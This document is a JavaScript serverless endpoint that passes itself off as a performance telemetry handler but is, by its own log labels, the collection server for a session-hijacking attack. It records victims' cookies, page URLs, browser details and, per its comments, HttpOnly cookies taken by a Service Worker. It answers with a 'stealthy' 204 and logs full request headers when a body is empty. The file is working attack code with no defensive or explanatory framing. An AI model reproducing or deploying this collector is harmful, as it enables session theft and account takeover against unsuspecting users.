// api/perf.js
export default async function handler(req, res) {
  // Only accept POST requests
  if (req.method !== 'POST') {
    return res.status(200).json({ status: 'Telemetry Active' });
  }

  try {
    let data = req.body;

    // Fallback: If body is empty or a string, try to parse it
    if (!data || (typeof data === 'string' && data.trim() === '')) {
      // In some cases, the body might be a string if content-type wasn't parsed
      if (typeof data === 'string' && data.trim() !== '') {
        try {
          data = JSON.parse(data);
        } catch (e) {
          // If it's not JSON, just log the raw string
          console.log(`=== RAW BODY CAPTURED @ ${new Date().toISOString()} ===`);
          console.log(`Raw: ${data}`);
          return res.status(204).end();
        }
      } else {
        // If body is completely empty, log a warning
        console.log(`=== EMPTY BODY RECEIVED @ ${new Date().toISOString()} ===`);
        console.log(`Headers: ${JSON.stringify(req.headers)}`);
        return res.status(204).end();
      }
    }

    // Generate a timestamp for logging
    const timestamp = new Date().toISOString();

    // Log the full payload to the Vercel Dashboard
    console.log(`=== SESSION HIJACK CAPTURED @ ${timestamp} ===`);
    console.log(`Source: ${data.source || 'N/A'}`);
    console.log(`User Agent: ${data.userAgent || 'N/A'}`);
    console.log(`Timezone: ${data.timezone || 'N/A'}`);
    console.log(`Resolution: ${data.resolution || 'N/A'}`);
    console.log(`URL: ${data.url || 'N/A'}`);
    console.log(`Readable Cookies: ${data.cookies || 'N/A'}`);

    // If the Service Worker caught the HttpOnly cookie, it will be here
    if (data.cookie) {
      console.log(`FULL COOKIE HEADER (HttpOnly included): ${data.cookie}`);
    } else {
      console.log(`FULL COOKIE HEADER: (Not captured by SW)`);
    }

    console.log("=== END CAPTURE ===\n");

    // Return 204 No Content (stealthy)
    res.status(204).end();
  } catch (error) {
    console.error("Hijack Error:", error);
    res.status(500).json({ error: error.message });
  }
}